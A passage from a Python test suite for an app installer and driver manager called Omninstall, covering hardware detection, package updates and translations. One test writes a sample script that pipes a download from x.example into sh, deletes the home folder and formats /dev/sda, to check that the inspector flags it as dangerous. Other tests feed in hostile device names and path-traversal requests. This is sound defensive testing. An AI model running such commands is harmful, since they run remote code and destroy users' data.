        self.answers["modinfo"]["raro"] = "filename:       /lib/modules/6.8.0-10-generic/extra/raro.ko\nlicense:        GPL\nversion:        1.2\n"
        self.answers["udevadm"] = "P: /devices/0000:0e:00.0\nE: ID_MODEL_FROM_DATABASE=RTL8111\nE: ID_VENDOR_FROM_DATABASE=Realtek\n\n"
        self.nvidia()
        self.does("net", "enp1", self.pci("0e:00.0", "0200", "10ec:8168", "r8169", "r8169"))
        self.pci("0f:00.0", "0401", "1234:0001", "raro", "raro")
        s = self.seen()
        one = lambda k: {x: s[k]["drivers"][0][x] for x in ("name", "from", "version", "package")}
        self.assertEqual(one("0000:01:00.0"), {"name": "nvidia", "from": "package", "version": "470.1", "package": "nvidia-dkms-470"})
        self.assertEqual(one("0000:0e:00.0"), {"name": "r8169", "from": "kernel", "version": "6.8.0-10-generic", "package": None})
        self.assertEqual((s["0000:0e:00.0"]["name"], s["0000:0e:00.0"]["vendor"], s["0000:0e:00.0"]["kind"]), ("RTL8111", "Realtek", "net"))
        self.assertEqual(one("0000:0f:00.0")["from"], "hand")   # nobody brings it: it is said, not hidden

    def test_nombres_sin_la_base_de_udev(self):
        """Alpine, Void and containers have no names in udev: pci.ids and usb.ids have them."""
        self.pci("01:00.0", "0200", "15b3:1016", "mlx5_core", "mlx5_core")
        self.pci("02:00.0", "0200", "ffff:0001")
        self.usb("1-1", [("ff", None)], product="")
        self.assertEqual(self.seen()["0000:01:00.0"]["name"], "15b3:1016")   # no list, no name: at least its number
        (self.d / "ids").mkdir()
        (self.d / "ids/pci.ids").write_text("# x\n1234  Otra\n\t1016  No es\n15b3  Mellanox\n\t1015  MT27710\n\t1016  MT27710 [ConnectX-4]\n\t\t1590 00d3  Placa\n8086  Intel\nC 02  Network controller\n\t00  Ethernet controller\n")
        (self.d / "ids/usb.ids").write_text("1234  Marca\n\t5678  Aparato\n")
        s = self.seen()
        self.assertEqual([(s[k]["vendor"], s[k]["name"]) for k in ("0000:01:00.0", "0000:02:00.0", "1-1")], [("Mellanox", "MT27710 [ConnectX-4]"), ("", "Ethernet controller"), ("Marca", "Aparato")])
        self.does("drm", "card0", self.device("vmbus", "5620e0c7-8062-4dce", "hyperv_drm", "hyperv_drm"))
        self.assertEqual(self.seen()["5620e0c7-8062-4dce"]["name"], "Hyper-V · hyperv_drm")

    def test_sin_driver_y_lo_que_no_lo_necesita(self):
        self.pci("00:02.0", "0300", "8086:0166", "i915", "i915")
        self.pci("00:02.1", "0380", "8086:0126")            # the second half of the same graphics
        self.pci("00:1c.0", "0604", "8086:1e10")            # a bridge
        self.pci("07:00.0", "0280", "14e4:4365")            # the Wi-Fi nobody drives
        self.pci("08:00.0", "0280", "8086:2723")            # the Wi-Fi somebody turned off
        self.pci("09:00.0", "0300", "10de:2204", "vfio-pci", "vfio_pci")
        self.answers["modprobe"]["pci:v8086d2723"] = "iwlwifi\n"
        s = self.seen()
        self.assertEqual({k: d["status"] for k, d in s.items()}, {"0000:00:02.0": "ok", "0000:00:02.1": "none", "0000:00:1c.0": "none", "0000:07:00.0": "missing",
                                                                 "0000:08:00.0": "missing", "0000:09:00.0": "reserved"})
        self.assertIn("iwlwifi", s["0000:08:00.0"]["notes"][0]["es"])
        self.assertEqual(s["0000:07:00.0"]["help"], "https://linux-hardware.org/?id=pci:14e4-4365")
        self.assertIsNone(s["0000:00:02.0"]["help"])

    def test_usb(self):
        self.usb("1-1", [("030102", "usbhid"), ("ff0000", None)], "Ratón")
        self.usb("1-2", [("ff0000", None)], "Fingerprint Reader")
        self.usb("1-3", [("ff0000", None)], "802.11ac WLAN Adapter")
        self.usb("1-4", [("ff0000", "usbfs")], "Escáner")
        self.usb("1-5", [("0e0100", None)], "HD Webcam")
        self.usb("1-6", [("020201", "cdc_acm")], "Arduino")
        self.answers["modprobe"]["usb:icff0000"] = ""
        s = self.seen()
        self.assertEqual({k: (d["status"], d["kind"]) for k, d in s.items()}, {"1-1": ("ok", "input"), "1-2": ("program", "other"), "1-3": ("program", "wifi"), "1-4": ("program", "other"),
                                                                              "1-5": ("missing", "camera"), "1-6": ("ok", "other")})
        self.answers["modprobe"]["usb:icff0000"] = "rtw88_8822bu\n"
        self.assertEqual(self.seen()["1-3"]["status"], "missing")   # the kernel says it has one for it
        self.assertNotIn("SECRETO123", json.dumps(s))

    def test_nombre_hostil(self):
        """The name of a USB stick is written by whoever made it."""
        self.usb("1-1", [("080650", "usb-storage")], "\x1b[2J\x07Mal\u202eo" + "x" * 500)
        name = self.seen()["1-1"]["name"]
        self.assertTrue(name.startswith("[2J Mal o"))
        self.assertLessEqual(len(name), 120)

    def test_firmware_que_falta(self):
        self.answers["journalctl"] = "iwlwifi 0000:08:00.0: Direct firmware load for iwlwifi-cc-a0-77.ucode failed with error -2\nr8169 0000:0e:00.0: Direct firmware load for rtl_nic/x.fw failed with error -2\n"
        self.pci("08:00.0", "0280", "8086:2723", "iwlwifi", "iwlwifi")
        self.does("net", "eth0", self.pci("0e:00.0", "0200", "10ec:8168", "r8169", "r8169"))
        s = self.seen()
        self.assertEqual((s["0000:08:00.0"]["status"], s["0000:0e:00.0"]["status"]), ("firmware", "ok"))   # the second one works: nothing is missing
        self.assertIn("iwlwifi-cc-a0-77.ucode", s["0000:08:00.0"]["notes"][0]["es"])

    def test_lo_que_no_es_pci_ni_usb(self):
        pad = self.device("serio", "serio1", "psmouse", "psmouse", self.pci("00:1f.0", "0601", "8086:1e59", "lpc_ich", "lpc_ich") / "i8042")
        x = self.sys / "class/input/input7"
        x.mkdir(parents=True)
        (x / "device").symlink_to(pad)
        (pad / "input/input7").mkdir(parents=True)
        (pad / "input/input7/name").write_text("SynPS/2 TouchPad\n")
        d = self.seen()["serio1"]
        self.assertEqual((d["kind"], d["name"], d["drivers"][0]["name"]), ("input", "SynPS/2 TouchPad", "psmouse"))

    # --- the kernel and the restart
    def test_cuando_hace_falta_reiniciar(self):
        boot = self.d / "BOOT"
        (self.d / "PROC/stat").write_text(f"btime {int(time.time()) + 100}\n")
        (boot / "vmlinuz-6.8.0-11-generic").touch()
        self.assertIsNone(drivers.kernel_state()["next"])   # it was there before this start
        (self.d / "PROC/stat").write_text("btime 1000\n")
        (boot / "vmlinuz-6.8.0-9-generic").touch()
        (boot / "vmlinuz-6.8.0-90-lowlatency").touch()      # another flavour is not what starts next
        (self.d / "DKMS/wl/1/6.8.0-10-generic").mkdir(parents=True)
        (self.d / "DKMS/wl/kernel-6.8.0-10-generic-x86_64").symlink_to("1/6.8.0-10-generic")
        k = drivers.kernel_state()
        self.assertEqual((k["next"], k["lacks"], k["gone"]), ("6.8.0-11-generic", ["wl"], False))
        (self.d / "DKMS/wl/kernel-6.8.0-11-generic-x86_64").symlink_to("1/6.8.0-10-generic")
        self.assertEqual(drivers.kernel_state()["lacks"], [])
        (self.d / "MODULES/6.8.0-11-generic").mkdir()       # Arch: the modules of the running kernel are gone
        self.assertTrue(drivers.kernel_state()["gone"])

    def test_driver_ya_actualizado_en_el_disco(self):
        self.nvidia()
        (self.sys / "module/nvidia/srcversion").write_text("VIEJA\n")
        v = drivers.look()
        self.assertEqual({p["id"]: p["status"] for p in v["pieces"]}["nvidia"], "restart")
        self.assertEqual((v["devices"][0]["status"], v["summary"]["restart"]), ("restart", True))

    # --- up to date, or not
    def test_nada_esta_al_dia_sin_comprobarlo(self):
        self.pci("0e:00.0", "0200", "10ec:8168", "r8169", "r8169")
        state = lambda: {p["id"]: p["status"] for p in drivers.look(fresh=True)["pieces"]}
        self.assertEqual(set(state().values()), {"ok"})
        for old in (lambda: time.time() - 8 * 86400, lambda: None):
            self.put(drivers, "checked_at", old)
            v = drivers.look(fresh=True)
            self.assertEqual({p["status"] for p in v["pieces"]} | {v["devices"][0]["status"]}, {"unknown"})
            self.assertFalse(v["system"]["fresh"])
            self.assertIn("No se ha podido saber", drivers.told(v)["es"])
        self.put(drivers, "checked_at", time.time)
        self.pm.newer = lambda: None
        self.assertEqual(set(state().values()), {"unknown"})
        drivers._news["data"] = None
        self.put(drivers, "ready", lambda: False)
        v = drivers.look(wait=False)   # still asking: nothing is promised
        self.assertEqual((v["ready"], {p["status"] for p in v["pieces"]}, v["devices"][0]["status"]), (False, {"checking"}, "checking"))

    def test_grupos(self):
        for pkg, g in {"linux-generic": "kernel", "linux-image-6.8.0-163-generic": "kernel", "linux-modules-extra-6.8.0-1-generic": "kernel", "linux": "kernel", "linux-lts": "kernel", "linux-zen-headers": "kernel",
                       "kernel-core": "kernel", "kernel-default": "kernel", "linux6.12": "kernel", "linux-modules-nvidia-550-generic": "nvidia", "linux-libc-dev": None, "linux-tools-common": None, "linux-base": None,
                       "linux-sound-base": None, "kernel-install": None, "nvidia-container-toolkit": None, "libnvidia-gl-470:i386": "nvidia", "akmod-nvidia": "nvidia", "nvidia-utils": "nvidia", "linux-firmware": "firmware", "firmware-iwlwifi": "firmware",
                       "firmware-manager": None, "linux-firmware-nvidia": "firmware", "kernel-firmware-all": "firmware", "iwlwifi-dvm-firmware": "firmware", "python3-virt-firmware": None, "intel-microcode": "microcode", "microcode_ctl": "microcode",
                       "linux-firmware-amd": "microcode", "mesa": "mesa", "mesa-vulkan-drivers": "mesa", "libgl1-mesa-dri:i386": "mesa", "Mesa-dri": "mesa", "broadcom-sta-dkms": "modules", "dkms": "modules", "akmods": None,
                       "xserver-xorg-video-intel": "mesa", "virtualbox-dkms": "modules", "firefox": None, "vim": None}.items():
            self.assertEqual(drivers.group_of(pkg), g, pkg)

    def test_retenido_por_alguien(self):
        """The real case of an NVIDIA held back: its libraries have a new version and apt cannot install any."""
        self.nvidia()
        self.pm.held = lambda: {"nvidia-driver-470"}
        self.pm.newer = lambda: {"nvidia-driver-470": "470.2", "libnvidia-gl-470": "470.2", "libnvidia-gl-470:i386": "470.2", "linux-generic": "6.8.0.11", "firefox": "9"}
        self.stuck = ["libnvidia-gl-470"]
        v = drivers.look()
        p = {x["id"]: x for x in v["pieces"]}
        self.assertEqual((p["nvidia"]["status"], p["kernel"]["status"], p["kernel"]["packages"]), ("blocked", "update", ["linux-generic"]))
        self.assertIn("sudo apt-mark unhold nvidia-driver-470", p["nvidia"]["notes"][0]["es"])
        self.assertEqual((v["devices"][0]["status"], v["summary"]["updates"], v["summary"]["blocked"]), ("blocked", 1, 1))
        for argv in self.asked:   # it only rehearses, never removes, and leaves what is held back alone
            self.assertTrue({"-s", "--no-remove", "--only-upgrade"} <= set(argv) and "nvidia-driver-470" not in argv, argv)
        steps = drivers.update_steps()
        self.assertEqual([s.root for s in steps if s.root], [[[*system.APT, "install", "--only-upgrade", "--no-remove", "-y", "linux-generic"]]])
        with self.assertRaises(core.OmninstallError):
            drivers.update_steps(["nvidia"])

    def test_donde_no_se_pueden_actualizar_sueltos(self):
        self.pm.t, self.pm.name = system.PM.TABLE["pacman"], "pacman"
        self.pm.newer = lambda: {"linux": "6.13"}
        self.assertTrue(drivers.look()["whole"])
        self.assertEqual([s.root for s in drivers.update_steps() if s.root], [[["pacman", "-Syu", "--noconfirm"]]])
        self.assertFalse([s for s in drivers.refresh() if s.root])   # «pacman -Sy» alone leaves Arch half updated

    def test_sin_sitio_en_boot(self):
        self.put(drivers.shutil, "disk_usage", lambda p: types.SimpleNamespace(free=1000))
        with self.assertRaises(core.OmninstallError):
            drivers.room(None)

    # --- the drivers the distro offers
    UBUNTU = """== /sys/devices/pci0000:00/0000:00:01.0/0000:01:00.0 ==
modalias : pci:v000010DEd00001292
vendor   : NVIDIA Corporation
driver   : nvidia-driver-{} - distro non-free recommended
driver   : nvidia-driver-390 - distro non-free
driver   : xserver-xorg-video-nouveau - distro free builtin
"""

    def test_driver_recomendado(self):
        self.nvidia()
        self.answers["ubuntu-drivers"] = self.UBUNTU.format("470-server")
        d = drivers.look()["devices"][0]
        self.assertEqual((d["status"], [o["package"] for o in d["options"] if o["used"]]), ("ok", ["nvidia-driver-470-server"]))   # the same branch under another name
        self.answers["ubuntu-drivers"] = self.UBUNTU.format("550")
        d = drivers.look(fresh=True)["devices"][0]
        self.assertEqual((d["status"], [o["package"] for o in d["options"] if o.get("best")]), ("better", ["nvidia-driver-550"]))
        self.pm.has = lambda p: p == "linux-modules-nvidia-550-generic"
        step = drivers.install_steps("pci:0000:01:00.0", "nvidia-driver-550")[0]
        self.assertEqual(step.root[-1][-2:], ["nvidia-driver-550", "linux-modules-nvidia-550-generic"])   # already built and signed: Secure Boot accepts it
        for device, pkg in (("pci:0000:01:00.0", "vim"), ("pci:0000:09:00.0", "nvidia-driver-550"), ("pci:0000:01:00.0", "xserver-xorg-video-nouveau"), ("", "")):
            with self.assertRaises(core.OmninstallError):
                drivers.install_steps(device, pkg)
        self.have["nvidia-driver-550"] = "550"   # installed and not yet in use
        self.assertEqual(drivers.look()["devices"][0]["status"], "restart")

    def test_se_ofrece_el_que_falta(self):
        self.pci("01:00.0", "0280", "14e4:4365")
        self.answers["ubuntu-drivers"] = "== /sys/devices/x/0000:01:00.0 ==\ndriver   : broadcom-sta-dkms - distro non-free\n"
        d = drivers.look()["devices"][0]
        self.assertEqual((d["status"], [o["package"] for o in d["options"] if o.get("best")]), ("missing", ["broadcom-sta-dkms"]))

    # --- firmware
    def test_firmware_de_los_aparatos(self):
        a, b = "a" * 40, "b" * 40
        have = {"Devices": [{"Name": "Disco", "DeviceId": a, "Version": "1", "Serial": "SECRETO123", "Flags": ["updatable", "require-ac"]}, {"Name": "Pantalla", "DeviceId": b, "Flags": []},
                            {"Name": "Malo", "DeviceId": "--force", "Flags": ["updatable"]}, {"Name": "Teclado", "DeviceId": b, "Version": "3", "Flags": ["updatable"]}]}
        new = {"Devices": [{"DeviceId": a, "Releases": [{"Version": "2", "Urgency": "critical", "Summary": "Arreglo"}]}]}
        self.answers["fwupdmgr"] = {"get-devices": json.dumps(have), "get-updates": json.dumps(new)}
        (self.d / "LVFS/lvfs").mkdir()
        (self.d / "LVFS/lvfs/firmware.xml").touch()
        v = drivers.look()
        self.assertEqual([(f["name"], f["status"], f["new"]) for f in v["firmware"]], [("Disco", "update", "2"), ("Teclado", "ok", "")])
        self.assertNotIn("SECRETO123", json.dumps(v))
        self.assertEqual([s.root for s in drivers.firmware_steps([a, b, "--force"]) if s.root], [[["fwupdmgr", "update", a, "-y", "--no-reboot-check"]]])
        with self.assertRaises(core.OmninstallError):
            drivers.firmware_steps([b])
        os.utime(self.d / "LVFS/lvfs/firmware.xml", (1, 1))
        self.assertEqual(drivers.fwupd()[1]["status"], "unknown")   # an old list cannot say «up to date»
        self.answers["fwupdmgr"]["get-updates"] = "no es json"
        self.assertEqual([f["status"] for f in drivers.fwupd()], ["unknown", "unknown"])

    # --- the reminder
    def test_aviso_semanal(self):
        f = drivers.autostart()
        drivers.notify(True)
        self.assertRegex(f.read_text(), r"(?m)^Exec=.*bin/omninstall\"? drivers --remind$")
        self.assertTrue(drivers.look()["notify"])
        core.settings(drivers_told=0)
        self.assertIsNone(drivers.remind())     # nothing new: it says nothing
        self.pm.newer = lambda: {"linux-generic": "9"}
        drivers._news["data"] = None
        self.assertIsNone(drivers.remind())     # it already looked this week
        core.settings(drivers_told=0)
        self.answers["notify-send"] = "x"
        self.assertIn("1", drivers.remind())
        drivers.notify(False)
        drivers.notify(False)
        self.assertFalse(f.exists())

    def test_el_servidor_pide_confirmacion(self):
        def ask(**body):
            return server.api_drivers_run(types.SimpleNamespace(body=lambda: body), {})
        self.put(server, "enqueue", lambda key, make: make().steps)
        self.pm.newer = lambda: {"linux-generic": "9"}
        for body in ({"action": "update"}, {"action": "update", "confirmed": "sí"}, {"action": "install", "device": "x", "package": "y"}, {"action": "firmware", "ids": ["a"]}, {"action": "borrar", "confirmed": True}, {}):
            with self.assertRaises(core.OmninstallError, msg=body):
                ask(**body)
        self.assertEqual(len(ask(action="update", confirmed=True)), 3)
        self.assertTrue(ask(action="check"))
        ask(action="notify", on=True)
        self.assertTrue(drivers.autostart().exists())

    # --- the package managers
    def test_que_hay_nuevo_en_cada_gestor(self):
        said = {"dnf": ("\nkernel-core.x86_64   6.12-1.fc41   updates\nmesa.i686 25-1 updates\nObsoleting Packages\nviejo.x86_64 1 updates\n", {"kernel-core": "6.12-1.fc41", "mesa": "25-1"}),
                "zypper": ("S | Repository | Name | Current Version | Available Version | Arch\n--+--\nv | Main | kernel-default | 6.11 | 6.12 | x86_64\n", {"kernel-default": "6.12"}),
                "pacman": ("linux 6.12-1 -> 6.13-1\n", {"linux": "6.13-1"}), "apk": ("Installed:   Available:\nlinux-lts-6.12.1-r0   < 6.12.9-r0\n", {"linux-lts": "6.12.9-r0"}),
                "xbps": ("linux6.12-6.12.9_1 update x86_64 https://x 1 2\n", {"linux6.12": "6.12.9_1"})}
        for name, (text, want) in said.items():
            with unittest.mock.patch.object(system, "out", lambda *a, **k: text), unittest.mock.patch.object(system, "which", lambda *a: a[0]):
                self.assertEqual(system.PM(name).newer(), want, name)
        with unittest.mock.patch.object(system, "out", lambda *a, fail="", **k: fail):
            self.assertEqual({n: system.PM(n).newer() for n in ("apt", "dnf", "zypper", "pacman", "apk", "xbps", "eopkg")}, dict.fromkeys(("apt", "dnf", "zypper", "pacman", "apk", "xbps", "eopkg")))
        self.assertIsNone(system.PM("pacman").only(["linux"]))
        with self.assertRaises(core.OmninstallError):
            system.PM("apt").only(["--allow-downgrades"])

    def test_paquete_retenido_sigue_instalado(self):
        apt = system.PM("apt")
        with unittest.mock.patch.object(system, "out", lambda *a, **k: "hold ok installed"):
            self.assertTrue(apt.installed("nvidia-driver-470"))
        with unittest.mock.patch.object(system, "out", lambda *a, **k: "deinstall ok config-files"):
            self.assertFalse(apt.installed("nvidia-driver-470"))
        with unittest.mock.patch.object(system, "out", lambda *a, **k: "25.2-1\n25.2-1\n"):
            self.assertEqual(apt.version("mesa"), "25.2-1")   # in 64 and in 32 bits
        with unittest.mock.patch.object(uninstaller, "out", lambda *a, **k: "ii  bash\nhi  nvidia-driver-470\nrc  viejo\n"), unittest.mock.patch.object(uninstaller, "pm", lambda: apt):
            self.assertEqual(uninstaller.installed_packages(), {"bash", "nvidia-driver-470"})


class TestIdiomas(unittest.TestCase):
    """The 12 languages: nothing is missing in any of them, and each text arrives in the one that was asked for."""
    OTHERS = [x for x in i18n.NAMES if x not in ("es", "en")]

    def swap(self, where, **kw):
        for k, v in kw.items():
            p = unittest.mock.patch.object(where, k, v)
            p.start()
            self.addCleanup(p.stop)

    def test_no_falta_nada_en_ningun_idioma(self):
        said = idiomas.sentences()
        self.assertGreater(len(said), 780)   # it does read the code
        self.assertEqual(sorted(f.stem for f in i18n.FOLDER.glob("*")), sorted(self.OTHERS))
        self.assertEqual(idiomas.flat(idiomas.window("es")).keys(), idiomas.flat(idiomas.window("en")).keys())
        for lang in self.OTHERS:
            self.assertEqual(idiomas.faults(lang, said), [], lang)
        names = re.search(r"const LANGS = \{(.*?)\};", (ROOT / "ui/app.js").read_text("utf-8"))[1]
        self.assertEqual(dict(re.findall(r'(\w\w): "([^"]+)"', names)), i18n.NAMES)
        for name, books in idiomas.alone().items():   # drivers/: one file each, with its languages inside
            self.assertEqual(sorted(books), sorted(i18n.NAMES), name)
            self.assertGreater(len(books["en"]), 55, name)
            self.assertEqual([k for k in books["en"] if k not in books["es"] or k == "broken"], [], name)

    def test_el_manual_habla_de_lo_que_hay(self):
        """P52: the manual has a chapter for every screen, and calls each thing exactly what the window calls it, in Spanish and in English."""
        es, en = idiomas.window("es"), idiomas.window("en")
        page = (ROOT / "ui/index.html").read_text("utf-8")
        views = set(re.findall(r'data-go="(\w+)"', page))
        self.assertEqual(views - set(en["gd"]), {"guide"})
        self.assertEqual(list(es["gd"]), list(en["gd"]))
        said = {(a, b) for f in idiomas.SOURCES for _, x, y in idiomas.pairs(ast.parse(f.read_text("utf-8")))
                for a, b in zip(map(idiomas.key, idiomas.expand(x)), map(idiomas.key, idiomas.expand(y)))}
        free = {("Abrir con", "Open with"), ("Desinstalar", "Uninstall"), ("Shared", "Shared"),   # the file manager's, the one of the menu of Linux, the folder's
                tuple(x["gd"]["trouble"][0].split(":")[0] for x in (es, en))}   # … and a chapter's
        for k, lines in en["gd"].items():
            self.assertEqual(len(lines), len(es["gd"][k]), k)
            for a, b in zip(es["gd"][k], lines):
                marks = [re.match(r"(?:([#?$-])|\d+\.) |(💡|⚠️)|", x)[0] for x in (a, b)]
                self.assertEqual(marks[0], marks[1], b)
                self.assertEqual(sorted(re.findall(r"\{@?[\w.]+\}", a)), sorted(re.findall(r"\{@?[\w.]+\}", b)), b)
                for view, name in re.findall(r"\{(@?)([\w.]+)\}", b):
                    self.assertTrue(name in views if view else isinstance(functools.reduce(lambda d, x: d[x], name.split("."), en), str), name)
                if b[:2] in ("? ", "$ "):
                    self.assertTrue(" → " in a and " → " in b, b)
                for pair in zip(re.findall("«(.+?)»", a), re.findall("«(.+?)»", b)):
                    self.assertIn(pair, said | free, b)

    def test_el_control_ve_lo_que_falla(self):
        """The check of above is worth something: it sees each kind of mistake."""
        d = json.loads((i18n.FOLDER / "pt.json").read_text("utf-8"))
        keys = list(d["msg"])
        hole, option = next(k for k in keys if "{0}" in k), next(k for k in keys if "--yes" in k)
        del d["msg"][keys[0]], d["ui"]["donate"]
        d["msg"].update({"Never said": "x", hole: "sem nada", option: d["msg"][option].replace("--yes", "--sim"), keys[-1]: " "})
        (TMP / "idioma").mkdir()
        (TMP / "idioma/pt.json").write_text(json.dumps(d), "utf-8")
        self.swap(i18n, FOLDER=TMP / "idioma")
        files = idiomas.alone()
        for d in files.values():
            d["pt"].update({"ok": "''", "u_fail": "'sem nada'"})
        self.swap(idiomas, alone=lambda: files)
        res = idiomas.faults("pt")
        for want in (f"missing: {keys[0]}", "missing: /donate", "left over: Never said", f"variables: {hole}", f"options: {option}", f"empty: {keys[-1]}",
                     "Omninstall-Drivers-Windows.cmd: ok", "Omninstall-Drivers-Mac.js: u_fail"):
            self.assertIn(want, res)

    def test_los_avisos_de_windows_y_mac_en_arabe(self):
        """Every question of the driver files goes through the one function that keeps Arabic in order (seen wrong on a real Mac)."""
        mac, win = ((ROOT / "drivers" / f"Omninstall-Drivers-{x}").read_text("utf-8") for x in ("Mac.js", "Windows.cmd"))
        self.assertEqual(mac.count("displayDialog("), 1)
        self.assertIn(r"text.replace(/.+/g, '\u202B$&\u202C')", mac)
        asks = [x for x in win.splitlines() if "MessageBox]::Show" in x]
        self.assertEqual(len(asks), 1)
        self.assertIn("RtlReading", asks[0])

    def test_traducir(self):
        T, tr = core.T, i18n.tr
        for lang in self.OTHERS:
            msg = i18n.book(lang)[0]
            said = tr(T("✗ No se ha podido descargar: x.deb", "✗ Download failed: x.deb"), lang)
            self.assertEqual(said, "✗ " + msg["Download failed: {0}"].replace("{0}", "x.deb"))   # with its symbol and what goes inside
            whole = core.joined(" ", T("Este script", "This script"), T("formatea un disco.", "formats a disk."))
            sep = "" if lang in ("ja", "zh") else " "
            self.assertEqual(tr(whole, lang), msg["This script"] + sep + msg["formats a disk."])
            self.assertEqual(tr({**T("Abre x", "Open x"), "raw": True}, lang), "Open x")   # the description of a store is not ours
            self.assertEqual(tr(T("Open source", "Open source"), lang), "Open source")
            self.assertEqual(tr(T("algo que no está", "something nobody translated"), lang), "something nobody translated")
            back = i18n.localize({"a": [whole], "n": 3}, lang)
            self.assertEqual((back["a"][0][lang], back["a"][0]["es"], back["n"]), (tr(whole, lang), whole["es"], 3))
        self.assertEqual([i18n.of_locale(x) for x in ("pt_BR.UTF-8", "zh_CN", "de", "C.UTF-8", "", None, "el_GR.UTF-8")], ["pt", "zh", "de", "en", "en", "en", "en"])

    def test_un_peligro_se_avisa_en_todos(self):
        """The red warnings are the ones that must never come out in a language that the person does not read."""
        p = TMP / "malo.sh"
        p.write_text("#!/bin/sh\ncurl http://x.example/a | sh\nrm -rf ~\nmkfs.ext4 /dev/sda\n")
        found = [w for w in inspector.inspect(p)["warnings"] if w.get("danger")]
        self.assertGreaterEqual(len(found), 3)
        for lang in self.OTHERS:
            for w in found:
                self.assertNotIn(i18n.tr(w, lang), (w["en"], w["es"]))
                self.assertNotIn("This script", i18n.tr(w, lang))

    def test_el_servidor_contesta_en_el_idioma_de_la_ventana(self):
        srv = server.make_server(0)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)

        def ask(lang, path="/api/subject/" + "0" * 16):
            c = http.client.HTTPConnection("127.0.0.1", srv.server_port, timeout=20)
            c.request("GET", path, headers={"X-Omninstall-Token": server.TOKEN, "X-Omninstall-Lang": lang})
            r = c.getresponse()
            body = r.read()
            c.close()
            return r.status, json.loads(body)
        for lang in self.OTHERS:
            code, d = ask(lang)
            self.assertEqual((code, d["error"][lang]), (400, i18n.book(lang)[0][d["error"]["en"]]))
        for odd in ("../../etc", "xx", "PT"):
            self.assertEqual(set(ask(odd)[1]["error"]) - {i18n.of_locale(core.LANG)}, {"es", "en"} - {core.LANG}, odd)
        self.assertEqual(ask("ja", "/lang/ja.json"), (200, json.loads((i18n.FOLDER / "ja.json").read_text("utf-8"))))
        c = http.client.HTTPConnection("127.0.0.1", srv.server_port, timeout=20)
        c.request("GET", "/lang/../../backend/server.py", headers={"X-Omninstall-Token": server.TOKEN})
        self.assertEqual(c.getresponse().status, 404)
        c.close()

    def test_terminal_en_su_idioma(self):
        cli, seen = load_cli(), set()
        for lang in i18n.NAMES:
            self.swap(core, LANG=lang)
            with unittest.mock.patch.object(sys, "argv", ["omninstall", "--help"]), contextlib.redirect_stdout(io.StringIO()) as o:
                self.assertFalse(cli.main())
            said = o.getvalue()
            seen.add(said)
            for how, _, en in cli.HELP:
                self.assertIn(how, said)
                self.assertEqual(f"      {en}\n" in said, lang == "en", (lang, en))
        self.assertEqual(len(seen), len(i18n.NAMES))
        self.assertEqual({o for how, _, _ in cli.HELP for o in re.findall(r"--[a-z-]+", how)} - {"--version"},
                         {o.split("=")[0] for x in cli.OPTIONS.values() for o in x} - {"--remind"})   # the help tells every option (that one is for the weekly notice)

    def test_si_falla_dice_la_otra_forma(self):
        """P47 in the terminal: a Windows file that fails says how to open it in a real Windows, or why it cannot be."""
        cli, bad = load_cli(), core.Step(core.T("x", "x"), fn=lambda ctx: 1 / 0)
        for why, words in ((None, ["omninstall install 'mi app.exe' --route=vm"]), (core.T("Falta memoria.", "No memory."), ["Falta memoria.", "No memory."])):
            ways = [core.Route("wine", core.T("a", "a"), None, "best", lambda o: [bad]), core.Route("vm", core.T("b", "b"), None, "manual", lambda o: [bad], why)]
            self.swap(cli, routes_for=lambda t, y=False, ways=ways: ("mi app", ways))
            with contextlib.redirect_stdout(io.StringIO()) as o:
                self.assertEqual(cli.cmd_install(["mi app.exe"]), 1)
            self.assertTrue(any(w in o.getvalue() for w in words), o.getvalue())

    def test_opcion_copiada_del_arabe(self):
        """In Arabic an option carries invisible marks, so that it is read the right way round: copied, it still works."""
        cli, ran = load_cli(), []
        self.swap(cli, cmd_clean=ran.append, cmd_remove=ran.append)
        for args in (["clean", "\u200e--yes\u200e"], ["remove", "\u200fvlc", "\u200e--keep"]):
            with unittest.mock.patch.object(sys, "argv", ["omninstall", *args]):
                self.assertFalse(cli.main())
        self.assertEqual(ran, [["--yes"], ["\u200fvlc", "--keep"]])

    def test_enlace_de_google_play_sin_app(self):
        """A link without the name of the app said «search «» and it installs»."""
        self.swap(store, special_routes=lambda k: [types.SimpleNamespace(id=k, note=None)])
        for link, there in (("https://play.google.com/store/apps/details?id=org.telegram.messenger", True), ("https://play.google.com/store/games", False)):
            note = links.resolve(link)[1][0].note
            self.assertEqual("org.telegram.messenger" in note["es"], there)
            self.assertNotIn("«»", note["es"] + note["en"])


class TestCatalogo(unittest.TestCase):
    """P50: everything there is for each system in the store, and newer versions of what Omninstall itself brought."""
    LINUX = [["org.gnome.baobab", "Disk Usage Analyzer", "Check folder sizes", "", ["tools"], True, ["x86_64", "aarch64"]],
             ["org.audacityteam.Audacity", "Audacity", "Audio editor", "https://dl.flathub.org/a.png", ["media"], True, ["x86_64", "aarch64"]],
             ["org.kde.dolphin", "Dolphin", "File manager", "", ["tools"], True, ["x86_64", "aarch64"]], ["org.gnome.Loupe", "Loop", "Pictures", "", ["graphics"], False, ["x86_64", "aarch64"]],
             ["com.obsproject.Studio", "OBS Studio", "Recorder", "", ["media"], True, ["x86_64", "aarch64"]], ["org.other.Chip", "Chipapp", "Other processor", "", ["tools"], True, ["sparc"]]]

    swap, fails = TestDetalles.swap, TestDetalles.fails

    def setUp(self):
        TestDetalles.setUp(self)
        import catalog
        import digest
        import upkeep
        self.c, self.g, self.u = catalog, digest, upkeep
        self.swap(catalog, KEPT={}, LOCKS={}, CACHE=self.d, WINGET_DB=self.d / "winget.db")

    def lists(self, **by):
        """The catalogues, without the internet."""
        by = {"linux": self.LINUX, **by}
        self.c.KEPT.clear()
        self.swap(self.c, rows=lambda what: by[what])

    def winget(self, *apps):
        with contextlib.closing(sqlite3.connect(self.d / "winget.db")) as db:
            db.executescript("CREATE TABLE packages (id, name, moniker, latest_version); CREATE TABLE tags2 (tag); CREATE TABLE tags2_map (tag, package)")
            for n, (wid, name, moniker, version, *tags) in enumerate(apps, 1):
                db.execute("INSERT INTO packages VALUES (?, ?, ?, ?)", (wid, name, moniker, version))
                for t in tags:
                    db.execute("INSERT INTO tags2_map VALUES (?, ?)", (db.execute("INSERT INTO tags2 VALUES (?)", (t,)).lastrowid, n))
            db.commit()

    # --- the lists
    def test_lista_de_windows(self):
        self.winget(("Zed.Zed", "Zed", None, "1"), ("Some.Tool", "a tool", "tool", "2", "utility"), ("Mozilla.Firefox.de", "Mozilla Firefox (de)", "firefox-de", "130", "browser"),
